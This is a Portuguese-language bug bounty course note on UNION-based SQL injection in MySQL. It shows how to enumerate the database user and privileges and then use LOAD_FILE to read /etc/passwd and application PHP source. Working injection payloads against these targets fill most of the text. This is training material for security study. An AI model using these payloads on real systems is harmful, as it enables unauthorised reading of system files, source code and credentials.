---
tipo: curso
notion_id: 1c3b843c69aa815c9ee0cac2f0a99a5c
fonte_url: https://app.notion.com/p/1c3b843c69aa815c9ee0cac2f0a99a5c
titulo_original: Reading Files
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQL Injection Fundamentals
- SQL Injection Notes
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:41:29.711Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQL Injection Fundamentals/SQL Injection Notes/Reading Files 1c3b843c69aa815c9ee0cac2f0a99a5c.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQL Injection Fundamentals
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Reading Files

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQL Injection Fundamentals|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Página: 14
Assunto: Exploitations

### Utilizando Injeção SQL para Outras Operações

Além de coletar dados de várias tabelas e bancos de dados dentro do SGBD, uma injeção SQL também pode ser utilizada para realizar muitas outras operações, como ler e escrever arquivos no servidor e até mesmo obter execução remota de código no servidor back-end.

### Privilégios

A leitura de dados é muito mais comum do que a escrita de dados, que é estritamente reservada para usuários privilegiados nos SGBDs modernos, pois pode levar à exploração do sistema, como veremos. Por exemplo, no MySQL, o usuário do banco de dados deve ter o privilégio FILE para carregar o conteúdo de um arquivo em uma tabela, depois extrair dados dessa tabela e ler arquivos. Então, vamos começar reunindo dados sobre os privilégios do nosso usuário dentro do banco de dados para decidir se vamos ler e/ou escrever arquivos no servidor back-end.

### Usuário do Banco de Dados

Primeiro, temos que determinar qual usuário somos dentro do banco de dados. Embora não precisemos necessariamente de privilégios de administrador de banco de dados (DBA) para ler dados, isso está se tornando mais necessário nos SGBDs modernos, já que apenas os DBAs recebem tais privilégios. O mesmo se aplica a outros bancos de dados comuns. Se tivermos privilégios de DBA, então é muito mais provável que tenhamos privilégios de leitura de arquivos. Se não tivermos, então precisamos verificar nossos privilégios para ver o que podemos fazer. Para conseguir encontrar nosso usuário atual no banco de dados, podemos usar qualquer uma das seguintes consultas:

```sql
SELECT USER()
SELECT CURRENT_USER()
SELECT user from mysql.user
```

Nossa carga útil de injeção UNION será a seguinte:

```sql
cn' UNION SELECT 1, user(), 3, 4-- -
```

ou

```sql
cn' UNION SELECT 1, user, 3, 4 from mysql.user-- -
```

O que nos dirá nosso usuário atual, que neste caso é root:

Isso é muito promissor, já que um usuário root provavelmente é um DBA, o que nos dá muitos privilégios.

![[99 - Anexos/GDS Defence/attachments/2db892d3-e36e-422a-8ee4-5636fc741164/Screenshot_2024-07-09_17-49-37.png]]

### Privilégios do Usuário

Agora que sabemos nosso usuário, podemos começar a procurar quais privilégios temos com esse usuário. Em primeiro lugar, podemos testar se temos privilégios de superadministrador com a seguinte consulta:

```sql
SELECT super_priv FROM mysql.user
```

Mais uma vez, podemos usar a seguinte carga útil com a consulta acima:

```sql
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user-- -
```

Se tivermos muitos usuários dentro do SGBD, podemos adicionar `WHERE user="root"` para mostrar apenas os privilégios do nosso usuário root atual:

```sql
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -
```

![[99 - Anexos/GDS Defence/attachments/298be610-784d-4f73-b260-24b0b431bad3/Screenshot_2024-07-09_17-50-54.png]]

A consulta retorna `Y`, o que significa YES, indicando privilégios de superusuário. Também podemos extrair outros privilégios que temos diretamente do esquema, com a seguinte consulta:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges-- -
```

A partir daqui, podemos adicionar `WHERE grantee="'root'@'localhost'"` para mostrar apenas os privilégios do nosso usuário root atual. Nossa carga útil seria:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -
```

E vemos todos os possíveis privilégios dados ao nosso usuário atual:

![[99 - Anexos/GDS Defence/attachments/3052ba89-5865-482b-a7e8-c4fae7e784f6/Screenshot_2024-07-09_17-52-06.png]]

Vemos que o privilégio FILE está listado para nosso usuário, permitindo-nos ler arquivos e potencialmente até escrever arquivos. Assim, podemos prosseguir tentando ler arquivos.

### LOAD_FILE

Agora que sabemos que temos privilégios suficientes para ler arquivos do sistema local, vamos fazer isso usando a função `LOAD_FILE()`. A função `LOAD_FILE()` pode ser usada no MariaDB / MySQL para ler dados de arquivos. A função recebe apenas um argumento, que é o nome do arquivo. A consulta a seguir é um exemplo de como ler o arquivo `/etc/passwd`:

```sql
SELECT LOAD_FILE('/etc/passwd');
```

Nota: Só poderemos ler o arquivo se o usuário do sistema operacional executando o MySQL tiver privilégios suficientes para lê-lo.

Semelhante a como temos usado uma injeção UNION, podemos usar a consulta acima:

```sql
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -
```

![[99 - Anexos/GDS Defence/attachments/5784b28c-6353-4392-96a0-2a23332c6fdb/Screenshot_2024-07-09_17-52-58.png]]

Conseguimos ler com sucesso o conteúdo do arquivo `passwd` através da injeção SQL. Infelizmente, isso pode ser potencialmente usado para vazar o código-fonte da aplicação também.

### Outro Exemplo

Sabemos que a página atual é `search.php`. O diretório raiz padrão do Apache é `/var/www/html`. Vamos tentar ler o código-fonte do arquivo em `/var/www/html/search.php`.

```sql
cn' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -
```

![[99 - Anexos/GDS Defence/attachments/3737d8dc-85e6-46d2-9dcd-b156121f43fb/Screenshot_2024-07-09_17-53-43.png]]

No entanto, a página acaba renderizando o código HTML dentro do navegador. O código-fonte HTML pode ser visualizado pressionando [Ctrl + U].

![[99 - Anexos/GDS Defence/attachments/160f591a-fc8a-47a6-8d28-3c1aa4925215/Screenshot_2024-07-09_17-54-26.png]]

O código-fonte nos mostra todo o código PHP, que poderia ser inspecionado mais adiante para encontrar informações sensíveis, como credenciais de conexão ao banco de dados ou encontrar mais vulnerabilidades.
